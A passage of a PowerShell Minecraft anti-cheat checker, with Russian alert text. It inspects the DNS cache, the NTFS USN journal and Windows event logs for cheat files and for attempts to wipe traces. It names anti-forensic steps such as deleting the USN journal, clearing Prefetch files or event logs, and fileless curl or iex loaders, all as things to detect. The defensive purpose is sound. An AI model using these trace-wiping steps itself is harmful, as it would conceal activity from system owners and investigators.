            $a.Title = ("[Defender История] Обнаруживалась угроза/кряк (ID $($th.ThreatID))")
            $a.Detail = if ($resPath) { "Файл из журнала угроз Defender (≤14д): $resPath" } else { "Запись в журнале обнаружений Windows Defender за последние 14 дней." }
            $a.Path = if ($resPath) { $resPath } else { "Defender ThreatID $($th.ThreatID)" }
            $a.Timestamp = if ($th.InitialDetectionTime) { ([DateTime]$th.InitialDetectionTime).ToString("yyyy-MM-dd HH:mm:ss") } else { "" }
            $Report.AntiSsAlerts.Add($a)
        }
    } catch {}
}

function Invoke-DnsCacheCheck {
    param([McSsChecker.FullSsReport]$Report)
    $cheatDomains = [McSsChecker.SignatureDatabase]::CheatDomains
    $entries = @()
    try {
        $entries = @(Get-DnsClientCache -ErrorAction Stop | Select-Object -ExpandProperty Entry -Unique)
    } catch {
        try {
            $raw = & ipconfig /displaydns 2>$null
            foreach ($line in $raw) {
                if ($line -match '^\s*([a-zA-Z0-9][a-zA-Z0-9\-\.]+\.[a-zA-Z]{2,})\s*$') { $entries += $matches[1] }
            }
        } catch {}
    }

    $seen = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($dom in $entries) {
        if ([string]::IsNullOrWhiteSpace($dom)) { continue }
        $low = $dom.ToLowerInvariant()
        foreach ($cd in $cheatDomains) {
            if ($low.Contains($cd) -and $seen.Add($low)) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "dns"
                $a.Severity = "low"
                $a.Title = "[DNS-кэш] Обращение к чит-домену: $dom"
                $a.Detail = "Система недавно резолвила DNS-запись чит-сайта/лоадера/альт-шопа."
                $a.Path = $dom
                $a.Timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
                $Report.BrowserDnsAlerts.Add($a)
                break
            }
        }
    }
}

function Invoke-UsnJournalCheck {
    param(
        [McSsChecker.FullSsReport]$Report,
        [bool]$IsAdmin
    )
    if (-not $IsAdmin) {
        $a = New-Object McSsChecker.ForensicAlert
        $a.Source = "usn"
        $a.Severity = "info"
        $a.Title = "USN Journal (JournalTrace) требует прав Администратора"
        $a.Detail = "Перезапустите чекер через [4] от имени Администратора, чтобы отследить недавно удалённые/переименованные .jar, .exe и .pf файлы в NTFS USN Journal."
        $a.Path = "C:\$Extend\$UsnJrnl"
        $a.Timestamp = ""
        $Report.UsnAlerts.Add($a)
        return
    }

    try {
        $qOut = & fsutil usn queryjournal C: 2>&1
        if ($LASTEXITCODE -ne 0) { return }
        $nextUsn = 0L
        foreach ($line in $qOut) {
            if ($line -match '0x([0-9a-fA-F]+)' -and ($line -match 'Next Usn|Следующий')) {
                $nextUsn = [Convert]::ToInt64($matches[1], 16)
            }
        }
        if ($nextUsn -le 0) { return }
        $startUsn = [Math]::Max(0L, $nextUsn - 50000000L)

        # Read recent tail of NTFS USN Journal via fsutil (fast!)
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = "fsutil.exe"
        $psi.Arguments = "usn readjournal C: startusn=$startUsn csv"
        $psi.RedirectStandardOutput = $true
        $psi.UseShellExecute = $false
        $psi.CreateNoWindow = $true
        $psi.StandardOutputEncoding = [System.Text.Encoding]::GetEncoding(866)
        $proc = [System.Diagnostics.Process]::Start($psi)

        $pfDeleted = 0
        $seenUsn = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
        $lineCount = 0
        while (-not $proc.StandardOutput.EndOfStream -and $lineCount -lt 120000) {
            $line = $proc.StandardOutput.ReadLine()
            $lineCount++
            if ([string]::IsNullOrWhiteSpace($line)) { continue }
            # CSV columns typically: usn, fileName, fileId, parentId, ts, reason...
            $low = $line.ToLowerInvariant()
            $isDelOrRen = $low.Contains("0x00000200") -or $low.Contains("0x00001000") -or $low.Contains("0x00002000") -or
                          $low.Contains("file delete") -or $low.Contains("rename:") -or $low.Contains("удаление") -or $low.Contains("переименование")
            if (-not $isDelOrRen) { continue }

            $cols = $line.Split(',')
            if ($cols.Length -lt 5) { continue }
            $fname = $cols[1].Trim('"').Trim()
            $tsStr = $cols[4].Trim('"').Trim()
            $fnLow = $fname.ToLowerInvariant()

            if ($fnLow.EndsWith(".pf") -and ($low.Contains("delete") -or $low.Contains("0x00000200") -or $low.Contains("удаление"))) {
                $pfDeleted++
                # Catch selective Prefetch deletion of JAVAW / PYTHON / SYSTEM loader .pf files (bypassing bulk-delete thresholds!)
                if (($fnLow.StartsWith("javaw.exe-") -or $fnLow.StartsWith("java.exe-") -or
                     $fnLow.StartsWith("pythonw.exe-") -or $fnLow.StartsWith("python.exe-") -or
                     $fnLow.StartsWith("py.exe-") -or $fnLow.StartsWith("system")) -and
                    $seenUsn.Add("selpf|" + $fnLow)) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "antiss"
                    $a.Severity = "high"
                    $a.Title = "[USN Journal] Точечное удаление Prefetch файла: $fname!"
                    $a.Detail = "Удалён конкретный .pf файл (javaw / python / loader) — прямой признак кнопки «Очистка»!"
                    $a.Path = "C:\Windows\Prefetch\$fname"
                    $a.Timestamp = $tsStr
                    $Report.AntiSsAlerts.Add($a)
                }
                continue
            }

            if (($fnLow -eq "latest.log" -or $fnLow.EndsWith(".log.gz") -or
                 $fnLow -eq "pcaapplaunchdic.txt" -or $fnLow -eq "pcageneraldb0.txt" -or
                 $fnLow -eq ".python_history" -or $fnLow -eq "recent-files.lst") -and
                ($low.Contains("delete") -or $low.Contains("0x00000200") -or $low.Contains("удаление")) -and
                $seenUsn.Add("anti|" + $fnLow)) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "antiss"
                $a.Severity = "high"
                $a.Title = "[USN Journal] Удаление артефакта/лога: $fname!"
                $a.Detail = "Удаление логов Minecraft или истории PCA/Python — попытка скрыть двойной майн или Python-инжект."
                $a.Path = $fname
                $a.Timestamp = $tsStr
                $Report.AntiSsAlerts.Add($a)
                continue
            }

            if (($fnLow.EndsWith(".py") -or $fnLow.EndsWith(".pyw")) -and -not $fnLow.StartsWith("tmp") -and
                $seenUsn.Add("py|" + $fnLow) -and $Report.UsnAlerts.Count -lt 60) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "usn"
                $a.Severity = "medium"
                $a.Title = "[USN Journal] Удаление/переименование Python-скрипта: $fname"
                $a.Detail = "Недавнее удаление/переименование .py/.pyw файла в NTFS-журнале."
                $a.Path = $fname
                $a.Timestamp = $tsStr
                $Report.UsnAlerts.Add($a)
                continue
            }

            if ($fnLow.EndsWith(".jar") -or $fnLow.EndsWith(".dll") -or $fnLow.EndsWith(".ahk") -or $fnLow.EndsWith(".amc") -or $fnLow.EndsWith(".exe")) {
                $isCheatName = $false
                foreach ($sig in [McSsChecker.SignatureDatabase]::All) {
                    if ($sig.DiskScan -and $fnLow.Contains($sig.Pattern)) { $isCheatName = $true; break }
                }
                if ($isCheatName -and $seenUsn.Add("cheat|" + $fnLow) -and $Report.UsnAlerts.Count -lt 60) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "usn"
                    $a.Severity = "high"
                    $a.Title = "[USN Journal] Удалён/переименован чит-файл: $fname"
                    $a.Detail = "Зафиксировано в NTFS USN Journal (JournalTrace)."
                    $a.Path = $fname
                    $a.Timestamp = $tsStr
                    $Report.UsnAlerts.Add($a)
                }
                elseif ($fnLow.EndsWith(".jar") -and $seenUsn.Add("jar|" + $fnLow) -and $Report.UsnAlerts.Count -lt 60) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "usn"
                    $a.Severity = "medium"
                    $a.Title = "[USN Journal] Удаление/переименование .jar: $fname"
                    $a.Detail = "Недавнее удаление или переименование JAR-мода в NTFS-журнале."
                    $a.Path = $fname
                    $a.Timestamp = $tsStr
                    $Report.UsnAlerts.Add($a)
                }
            }
        }
        try { if (-not $proc.HasExited) { $proc.Kill() } } catch {}

        if ($pfDeleted -ge 5) {
            $a = New-Object McSsChecker.ForensicAlert
            $a.Source = "antiss"
            $a.Severity = "high"
            $a.Title = "[USN Journal] Массовое удаление файлов Prefetch ($pfDeleted шт.)!"
            $a.Detail = "В журнале NTFS зафиксировано массовое удаление .pf файлов — явная попытка очистить следы перед проверкой!"
            $a.Path = "C:\Windows\Prefetch"
            $a.Timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
            $Report.AntiSsAlerts.Add($a)
        }
    } catch {}
}

function Invoke-EventLogTamperingCheck {
    param([McSsChecker.FullSsReport]$Report)
    $since = (Get-Date).AddHours(-72)

    # 1. System EventLog (readable without Admin!): Event 104 (log cleared), Event 1 Kernel-General (time changed), Event 7036/7040 (forensic services stopped)
    try {
        $sysEvs = @(Get-WinEvent -FilterHashtable @{ LogName = 'System'; Id = 104; StartTime = $since } -MaxEvents 5 -ErrorAction SilentlyContinue)
        foreach ($ev in $sysEvs) {
            $a = New-Object McSsChecker.ForensicAlert
            $a.Source = "eventlog"
            $a.Severity = "high"
            $a.Title = "[EventLog 104] Журнал событий System был очищен!"
            $a.Detail = "Очистка системного журнала событий за последние 72 часа (анти-SS)."
            $a.Path = "EventLog: System (ID 104)"
            $a.Timestamp = $ev.TimeCreated.ToString("yyyy-MM-dd HH:mm:ss")
            $Report.AntiSsAlerts.Add($a)
        }
    } catch {}

    try {
        $timeEvs = @(Get-WinEvent -FilterHashtable @{ LogName = 'System'; ProviderName = 'Microsoft-Windows-Kernel-General'; Id = 1; StartTime = $since } -MaxEvents 10 -ErrorAction SilentlyContinue)
        $manualChanges = 0
        foreach ($ev in $timeEvs) {
            # Filter out tiny automatic NTP syncs (Reason=2 or tiny drift); check large jumps or user changes
            $msg = [string]$ev.Message
            if ($msg -match 'Reason:\s*1|причина:\s*1' -or ($ev.Properties.Count -ge 3 -and $ev.Properties[2].Value -eq 1)) {
                $manualChanges++
                if ($manualChanges -le 2) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "eventlog"
                    $a.Severity = "high"
                    $a.Title = "[EventLog] Системное время Windows изменялось вручную!"
                    $a.Detail = "Подмена системных часов часто используется для сокрытия даты изменения/запуска читов."
                    $a.Path = "Kernel-General (ID 1)"
                    $a.Timestamp = $ev.TimeCreated.ToString("yyyy-MM-dd HH:mm:ss")
                    $Report.AntiSsAlerts.Add($a)
                }
            }
        }
    } catch {}

    # 2. Application EventLog: Event 3079 (USN Journal deleted!)
    try {
        $usnDel = @(Get-WinEvent -FilterHashtable @{ LogName = 'Application'; Id = 3079; StartTime = $since } -MaxEvents 5 -ErrorAction SilentlyContinue)
        foreach ($ev in $usnDel) {
            $a = New-Object McSsChecker.ForensicAlert
            $a.Source = "eventlog"
            $a.Severity = "high"
            $a.Title = "[EventLog 3079] NTFS USN Journal был УДАЛЁН!"
            $a.Detail = "Зафиксировано удаление USN-журнала (fsutil usn deletejournal) — прямой признак зачистки следов!"
            $a.Path = "EventLog: Application (ID 3079)"
            $a.Timestamp = $ev.TimeCreated.ToString("yyyy-MM-dd HH:mm:ss")
            $Report.AntiSsAlerts.Add($a)
        }
    } catch {}

    # 3. Security EventLog (requires Admin): Event 1102 (Security log cleared), Event 4616 (System time changed)
    try {
        $secEvs = @(Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 1102, 4616; StartTime = $since } -MaxEvents 5 -ErrorAction SilentlyContinue)
        foreach ($ev in $secEvs) {
            $a = New-Object McSsChecker.ForensicAlert
            $a.Source = "eventlog"
            $a.Severity = "high"
            $a.Title = if ($ev.Id -eq 1102) { "[EventLog 1102] Журнал безопасности Security был очищен!" } else { "[EventLog 4616] Системное время изменено (Security)!" }
            $a.Detail = "Критическое событие анти-SS в журнале Security Windows."
            $a.Path = "EventLog: Security (ID $($ev.Id))"
            $a.Timestamp = $ev.TimeCreated.ToString("yyyy-MM-dd HH:mm:ss")
            $Report.AntiSsAlerts.Add($a)
        }
    } catch {}

    # 4. Windows Defender Operational Log: Real-Time Protection disabled (5001) or Threat Detected (1116/1117)
    try {
        $defEvs = @(Get-WinEvent -FilterHashtable @{ LogName = 'Microsoft-Windows-Windows Defender/Operational'; Id = 5001, 1116, 1117; StartTime = $since } -MaxEvents 8 -ErrorAction SilentlyContinue)
        $seenDef = New-Object 'System.Collections.Generic.HashSet[string]'
        foreach ($ev in $defEvs) {
            $k = "$($ev.Id)|$($ev.TimeCreated.ToString('yyyyMMddHHmm'))"
            if (-not $seenDef.Add($k)) { continue }
            $a = New-Object McSsChecker.ForensicAlert
            $a.Source = "defender"
            $a.Severity = if ($ev.Id -eq 5001) { "high" } else { "medium" }
            $a.Title = if ($ev.Id -eq 5001) { "[Defender 5001] Защита в реальном времени Windows Defender отключалась!" } else { "[Defender $($ev.Id)] Антивирус фиксировал угрозу/инжектор" }
            $msg = ([string]$ev.Message -replace '\s+', ' ').Trim()
            $a.Detail = if ($msg.Length -gt 180) { $msg.Substring(0, 180) + "..." } else { $msg }
            $a.Path = "Windows Defender Operational (ID $($ev.Id))"
            $a.Timestamp = $ev.TimeCreated.ToString("yyyy-MM-dd HH:mm:ss")
            $Report.AntiSsAlerts.Add($a)
        }
    } catch {}

    # 5. System EventLog 7036: Forensic service (DPS/PcaSvc/SysMain/Dnscache) entered Stopped state in last 12h!
    try {
        $svcEvs = @(Get-WinEvent -FilterHashtable @{ LogName = 'System'; Id = 7036; StartTime = (Get-Date).AddHours(-12) } -MaxEvents 60 -ErrorAction SilentlyContinue)
        $seenSvcStop = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
        foreach ($ev in $svcEvs) {
            $m = [string]$ev.Message
            if (($m -match 'Diagnostic Policy Service|Служба политики диагностики|Program Compatibility Assistant|Служба помощника по совместимости|SysMain|DNS Client|DNS-клиент') -and
                ($m -match 'stopped|остановлена')) {
                $short = ($m -replace '\s+', ' ').Trim()
                if ($seenSvcStop.Add($short.Substring(0, [Math]::Min(40, $short.Length)))) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "eventlog"
                    $a.Severity = "high"
                    $a.Title = "[EventLog 7036] Критическая служба Windows останавливалась за последние 12ч!"
                    $a.Detail = if ($short.Length -gt 180) { $short.Substring(0, 180) + "..." } else { $short }
                    $a.Path = "EventLog: System (ID 7036)"
                    $a.Timestamp = $ev.TimeCreated.ToString("yyyy-MM-dd HH:mm:ss")
                    $Report.AntiSsAlerts.Add($a)
                }
            }
        }
    } catch {}

    # 6. PowerShell Operational EventLog 4104 (Script Block Logging): catches fileless curl|AutoHotkey / iex / obfuscated loaders even if ConsoleHost_history.txt was wiped!
    try {
        $psEvs = @(Get-WinEvent -FilterHashtable @{ LogName = 'Microsoft-Windows-PowerShell/Operational'; Id = 4104; StartTime = (Get-Date).AddHours(-48) } -MaxEvents 80 -ErrorAction SilentlyContinue)
        $seenPsEv = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
        foreach ($ev in $psEvs) {
            $msg = [string]$ev.Message
            if ([string]::IsNullOrWhiteSpace($msg) -or $msg.Length -lt 16) { continue }
            $lowMsg = $msg.ToLowerInvariant()
            if ($lowMsg.Contains("enjoy.bat") -or $lowMsg.Contains("mcsschecker") -or $lowMsg.Contains("detectfilelesspipeloader")) { continue }

            $pipeSnip = ""
            $pipeHit = [McSsChecker.LiveMemoryScanner]::DetectFilelessPipeLoader($msg, [ref]$pipeSnip)
            if ($pipeHit -ne $null -and $seenPsEv.Add("pipe|" + $pipeSnip)) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "eventlog"
                $a.Severity = "high"
                $a.Title = "[PowerShell EventLog 4104] Бесфайловый AHK/сетевой лоадер через пайп!"
                $a.Detail = if ($pipeSnip) { $pipeSnip } else { $pipeHit }
                $a.Path = "EventLog: PowerShell/Operational (ID 4104)"
                $a.Timestamp = $ev.TimeCreated.ToString("yyyy-MM-dd HH:mm:ss")
                foreach ($ln in ($msg -split "`r?`n" | Select-Object -First 30)) { $a.ContextLines.Add("   " + $ln) }
                $Report.WindowsTraceAlerts.Add($a)
                continue
            }
            $nSnip = ""
            $nDec = ""
            $nHit = [McSsChecker.LiveMemoryScanner]::DetectNodeKoffiLoader($msg, [ref]$nSnip, [ref]$nDec)
            if ($nHit -ne $null -and $seenPsEv.Add("node|" + $nSnip)) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "eventlog"
                $a.Severity = "high"
                $a.Title = "[PowerShell EventLog 4104] Node.js / koffi лоадер!"
                $a.Detail = if ($nSnip) { $nSnip } else { $nHit }
                $a.Path = "EventLog: PowerShell/Operational (ID 4104)"
                $a.Timestamp = $ev.TimeCreated.ToString("yyyy-MM-dd HH:mm:ss")
                foreach ($ln in ($msg -split "`r?`n" | Select-Object -First 30)) { $a.ContextLines.Add("   " + $ln) }
                if (-not [string]::IsNullOrEmpty($nDec)) {
                    $a.ContextLines.Add("")
                    $a.ContextLines.Add("── декодированный JS-пейлоад ──")
                    foreach ($dl in ($nDec -split "`r?`n")) { if ($dl.Length -gt 0) { $a.ContextLines.Add("   " + $dl) } }
                }
                $Report.WindowsTraceAlerts.Add($a)
            }
        }
    } catch {}
}

function Finalize-ReportSummary {
    param([McSsChecker.FullSsReport]$Report)
    $high = 0
    $med = 0

    foreach ($p in $Report.LiveProcesses) {
        if ($p.UnbackedPeCount -gt 0) { $high += $p.UnbackedPeCount }
        if ($p.JvmFlagsAlerts.Count -gt 0) { $high += $p.JvmFlagsAlerts.Count }
        if ($p.SuspiciousDlls.Count -gt 0) { $high += $p.SuspiciousDlls.Count }
        foreach ($rm in $p.RamMatches) {
            if ($rm.Severity -eq "high") { $high++ }
            elseif ($rm.Severity -eq "medium") { $med++ }
        }
    }
    $allAlertLists = @(
        $Report.RunningToolsAlerts, $Report.ResourcepackAlerts,
        $Report.ConfigAlerts, $Report.LogAlerts,
        $Report.WindowsTraceAlerts, $Report.BrowserDnsAlerts,
        $Report.UsnAlerts, $Report.AntiSsAlerts
    )
    foreach ($list in $allAlertLists) {
        foreach ($a in $list) {
            if ($a.Severity -eq "high") { $high++ }
            elseif ($a.Severity -eq "medium") { $med++ }
        }
    }

    $Report.TotalMods = $Report.Mods.Count
    foreach ($m in $Report.Mods) {
        if ($m.Verdict -eq "forbidden") { $Report.ForbiddenMods++; $high++ }
        elseif ($m.Verdict -eq "suspicious") { $Report.SuspiciousMods++; $med++ }
        elseif ($m.Verdict -eq "clean") { $Report.CleanMods++ }
    }

    # Compute Echo-style PC Cleaning / Tampering Score (0..100%)
    $score = 0
    foreach ($a in $Report.AntiSsAlerts) {
        $t = $a.Title.ToLowerInvariant()
        if ($t.Contains("1102") -or $t.Contains("104")) { $score += 35; $Report.CleaningReasons.Add("+35% Очищен журнал событий Windows") }
        elseif ($t.Contains("3079")) { $score += 35; $Report.CleaningReasons.Add("+35% Удалён NTFS USN Journal") }
        elseif ($t.Contains("массовое удаление файлов prefetch") -or $t.Contains("точечное удаление prefetch")) { $score += 35; $Report.CleaningReasons.Add("+35% " + $a.Title) }
        elseif ($t.Contains("отсутствует javaw.exe") -or $t.Contains("аномально мало .pf") -or $t.Contains("папка prefetch пуста")) { $score += 30; $Report.CleaningReasons.Add("+30% " + $a.Title) }
        elseif ($t.Contains("перезапускалась после загрузки") -or $t.Contains("останавливалась за последние")) { $score += 25; $Report.CleaningReasons.Add("+25% " + $a.Title) }
        elseif ($t.Contains("двойной майн") -or $t.Contains("подмена клиента") -or $t.Contains("синхронизация")) { $score += 25; $Report.CleaningReasons.Add("+25% " + $a.Title) }
        elseif ($t.Contains("удаление артефакта") -or $t.Contains("очистки следов")) { $score += 25; $Report.CleaningReasons.Add("+25% " + $a.Title) }
        elseif ($t.Contains("defender 5001")) { $score += 20; $Report.CleaningReasons.Add("+20% Отключалась защита Windows Defender") }
        elseif ($t.Contains("время")) { $score += 25; $Report.CleaningReasons.Add("+25% Изменение системного времени") }
        elseif ($t.Contains("папка mods изменялась")) { $score += 30; $Report.CleaningReasons.Add("+30% Папка mods изменена после запуска игры") }
        elseif ($t.Contains("остановлена системная служба")) { $score += 20; $Report.CleaningReasons.Add("+20% " + $a.Title) }
        elseif ($t.Contains("explorer.exe")) { $score += 15; $Report.CleaningReasons.Add("+15% Недавний перезапуск explorer.exe") }
        elseif ($t.Contains("исключение windows defender")) { $score += 10; if ($Report.CleaningReasons.Count -lt 12) { $Report.CleaningReasons.Add("+10% Исключение Defender: " + $a.Path) } }
    }
    foreach ($a in $Report.WindowsTraceAlerts) {
        $t = $a.Title.ToLowerInvariant()
        if ($t.Contains("папка prefetch пуста")) { $score += 30; $Report.CleaningReasons.Add("+30% Пустая папка Prefetch") }
        elseif ($t.Contains("bleachbit") -or $t.Contains("privazer") -or $t.Contains("ccleaner")) { $score += 20; $Report.CleaningReasons.Add("+20% Найдены следы утилиты очистки ПК") }
        elseif ($t.Contains("удалён после запуска") -or $t.Contains("отключённого usb")) { $score += 15; if ($Report.CleaningReasons.Count -lt 12) { $Report.CleaningReasons.Add("+15% " + $a.Title) } }
    }
    foreach ($a in $Report.LogAlerts) {
        if ($a.Title.ToLowerInvariant().Contains("пустой latest.log")) { $score += 15; $Report.CleaningReasons.Add("+15% Пустой latest.log") }
    }
    foreach ($a in $Report.RunningToolsAlerts) {
        $t = $a.Title.ToLowerInvariant()
        if ($t.Contains("allocconsole") -or $t.Contains("инжект в ") -or $t.Contains("manual-map в ")) {
            $score += 30
            if ($Report.CleaningReasons.Count -lt 12) { $Report.CleaningReasons.Add("+30% " + $a.Title) }
        }
    }
    $Report.CleaningScore = [Math]::Min(100, $score)

    # Sort Unified Timeline (LastActivityView) newest-first and cap to 250 entries
    if ($Report.Timeline.Count -gt 1) {
        $sortedTl = @($Report.Timeline | Sort-Object -Property Timestamp -Descending | Select-Object -First 250)
        $Report.Timeline.Clear()
        foreach ($te in $sortedTl) { $Report.Timeline.Add($te) }
    }

    $Report.TotalHighAlerts = $high
    $Report.TotalMediumAlerts = $med

    if ($high -gt 0 -or $Report.ForbiddenMods -gt 0) { $Report.OverallVerdict = "forbidden" }
    elseif ($med -gt 0 -or $Report.SuspiciousMods -gt 0 -or $Report.CleaningScore -ge 30) { $Report.OverallVerdict = "suspicious" }
    else { $Report.OverallVerdict = "clean" }
}

# ============================================================================
#  Main CLI & Interactive Console Loop (100% Console-Native, Zero HTML)
# ============================================================================
$rawArgs = Parse-RawArgs
$jsonOut = $false
$noPause = $false
$cliMode = ""
$forcePid = 0
$cliPaths = New-Object System.Collections.Generic.List[string]

for ($idx = 0; $idx -lt $rawArgs.Count; $idx++) {
    $a = $rawArgs[$idx]
    if ($a -eq "--json") { $jsonOut = $true }
    elseif ($a -eq "--no-pause") { $noPause = $true }
    elseif ($a -eq "--full") { $cliMode = "full" }
    elseif ($a -eq "--ram") { $cliMode = "ram" }
    elseif ($a -eq "--pid" -and ($idx + 1) -lt $rawArgs.Count) {
        $idx++
        [void][int]::TryParse($rawArgs[$idx], [ref]$forcePid)
    }
    elseif ($a -ne "--no-open" -and $a -ne "--open") { $cliPaths.Add($a) }
}

if ($cliPaths.Count -gt 0 -and $cliMode -eq "") { $cliMode = "static" }
$isAdmin = Test-IsAdmin
$sigTotal = [McSsChecker.SignatureDatabase]::All.Count
$firstRun = $true

while ($true) {
    $swTotal = [System.Diagnostics.Stopwatch]::StartNew()
    $mode = if ($firstRun) { $cliMode } else { "" }
    $targetPaths = New-Object System.Collections.Generic.List[string]
    if ($firstRun) { foreach ($cp in $cliPaths) { $targetPaths.Add($cp) } }
    $firstRun = $false

    if ($mode -eq "") {
        $choice = [McSsChecker.EnjoyConsoleUi]::ShowClickableMenu($isAdmin, $sigTotal)
        if ($choice -eq "exit" -or [string]::IsNullOrWhiteSpace($choice)) { break }

        if ($choice -eq "1") { $mode = "full" }
        elseif ($choice -eq "2") { $mode = "ram" }
        elseif ($choice -eq "3") {
            $mode = "static"
            [McSsChecker.EnjoyConsoleUi]::DrawLogoHeader($isAdmin, $sigTotal)
            $autoGds = Find-GameDirs -ExtraDirs $null
            $autoMods = Find-ModsFoldersFromGameDirs -GameDirs $autoGds
            if ($autoMods.Count -gt 0) {
                Write-Host "    найденные папки mods:" -ForegroundColor White
                for ($i = 0; $i -lt $autoMods.Count; $i++) {
                    $cnt = @(Get-ChildItem -LiteralPath $autoMods[$i] -Filter "*.jar" -File -Recurse -ErrorAction SilentlyContinue).Count
                    Write-Host ("     [{0}]  {1}  ({2} .jar)" -f ($i + 1), $autoMods[$i], $cnt) -ForegroundColor Gray
                }
                Write-Host "     [a]  проверить все найденные папки" -ForegroundColor White
                Write-Host ""
                Write-Host -NoNewline "    номер, [a] или путь к .jar (Enter — назад) > " -ForegroundColor DarkGray
                $mInp = ([Console]::ReadLine()).Trim().Trim('"')
                $n = 0
                if ($mInp -ieq "a") { foreach ($am in $autoMods) { $targetPaths.Add($am) } }
                elseif ([int]::TryParse($mInp, [ref]$n) -and $n -ge 1 -and $n -le $autoMods.Count) { $targetPaths.Add($autoMods[$n - 1]) }
                elseif (-not [string]::IsNullOrWhiteSpace($mInp)) { $targetPaths.Add($mInp) }
                else { $mode = ""; continue }
            } else {
                Write-Host -NoNewline "    перетащи .jar или папку mods сюда (Enter — назад) > " -ForegroundColor Gray
                $mInp = ([Console]::ReadLine()).Trim().Trim('"')
                if ([string]::IsNullOrWhiteSpace($mInp)) { $mode = ""; continue }
                $targetPaths.Add($mInp)
            }
        }
        elseif ($choice -eq "4" -and -not $isAdmin) {
            Start-Process -FilePath "cmd.exe" -ArgumentList "/c `"$env:MC_SCRIPT`"" -Verb RunAs
            break
        }
        elseif ($choice -eq "d") {
            $mode = "static"
            [McSsChecker.EnjoyConsoleUi]::DrawLogoHeader($isAdmin, $sigTotal)
            Write-Host -NoNewline "    перетащи .jar или папку mods и нажми Enter (пусто — назад) > " -ForegroundColor Gray
            $mInp = ([Console]::ReadLine()).Trim().Trim('"')
            if ([string]::IsNullOrWhiteSpace($mInp)) { $mode = ""; continue }
            $targetPaths.Add($mInp)
        }
        else {
            $mode = "static"
            $targetPaths.Add($choice)
        }
    }

    $report = New-Object McSsChecker.FullSsReport
    $report.GeneratedAt = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
    $report.Mode = $mode
    $report.IsAdmin = $isAdmin
    $report.ComputerName = $env:COMPUTERNAME
    $report.UserName = $env:USERNAME

    if (-not $jsonOut) {
        [McSsChecker.EnjoyConsoleUi]::StartDancer("подготовка проверки", $isAdmin, $sigTotal)
    }

    try {
        if ($mode -eq "full" -or $mode -eq "ram") {
            if (-not $jsonOut) { [McSsChecker.EnjoyConsoleUi]::SetDancerStatus("сканирую jvm, python, explorer, dps и сокеты") }
            Invoke-LiveProcessAndRamScan -Report $report -ForcePid $forcePid -Silent $true -IsAdmin $isAdmin
            Invoke-DualMcSyncCheck -Report $report
            if ($mode -eq "ram") {
                $ramGameDirs = New-Object System.Collections.Generic.List[string]
                foreach ($lp in $report.LiveProcesses) {
                    if (-not [string]::IsNullOrWhiteSpace($lp.DetectedGameDir)) { $ramGameDirs.Add($lp.DetectedGameDir) }
                }
                $allGds = Find-GameDirs -ExtraDirs $ramGameDirs
                $emptySet = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
                [McSsChecker.ForensicScanner]::ScanDualMinecraftAndLogs($allGds, $report.LiveProcesses, $emptySet, $report.LogAlerts, $report.AntiSsAlerts, $report.Timeline)
            }
        }

        if ($mode -eq "full" -or $mode -eq "static") {
            $extraGameDirs = New-Object System.Collections.Generic.List[string]
            foreach ($lp in $report.LiveProcesses) {
                if (-not [string]::IsNullOrWhiteSpace($lp.DetectedGameDir)) { $extraGameDirs.Add($lp.DetectedGameDir) }
            }
            $gameDirs = Find-GameDirs -ExtraDirs $extraGameDirs
            if ($mode -eq "full") {
                $modsDirs = Find-ModsFoldersFromGameDirs -GameDirs $gameDirs
                foreach ($md in $modsDirs) { $targetPaths.Add($md); $report.ScannedFolders.Add($md) }
                foreach ($lp in $report.LiveProcesses) {
                    foreach ($ep in $lp.ExtraModPaths) {
                        if (Test-Path -LiteralPath $ep) { $targetPaths.Add($ep); $report.ScannedFolders.Add($ep) }
                    }
                }
            } else {
                foreach ($tp in $targetPaths) { $report.ScannedFolders.Add($tp) }
            }

            if (-not $jsonOut) { [McSsChecker.EnjoyConsoleUi]::SetDancerStatus("разбираю байткод и mixin в .jar модах") }
            if ($targetPaths.Count -gt 0) {
                $modsRes = [McSsChecker.JarStaticAnalyzer]::AnalyzePaths($targetPaths)
                foreach ($mr in $modsRes) { $report.Mods.Add($mr) }
            }
        }

        if ($mode -eq "full") {
            $extraGameDirs = New-Object System.Collections.Generic.List[string]
            foreach ($lp in $report.LiveProcesses) {
                if (-not [string]::IsNullOrWhiteSpace($lp.DetectedGameDir)) { $extraGameDirs.Add($lp.DetectedGameDir) }
            }
            $gameDirs = Find-GameDirs -ExtraDirs $extraGameDirs

            if (-not $jsonOut) { [McSsChecker.EnjoyConsoleUi]::SetDancerStatus("проверяю двойной майн, ресурспаки, конфиги и логи") }
            [McSsChecker.ForensicScanner]::ScanResourcepacks($gameDirs, $report.ResourcepackAlerts)
            [McSsChecker.ForensicScanner]::ScanCheatConfigs($gameDirs, $report.ConfigAlerts)
            $curNames = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
            foreach ($m in $report.Mods) { [void]$curNames.Add($m.FileName) }
            [McSsChecker.ForensicScanner]::ScanDualMinecraftAndLogs($gameDirs, $report.LiveProcesses, $curNames, $report.LogAlerts, $report.AntiSsAlerts, $report.Timeline)

            if (-not $jsonOut) { [McSsChecker.EnjoyConsoleUi]::SetDancerStatus("проверяю bam, pcasvc, shimcache, prefetch, python idle") }
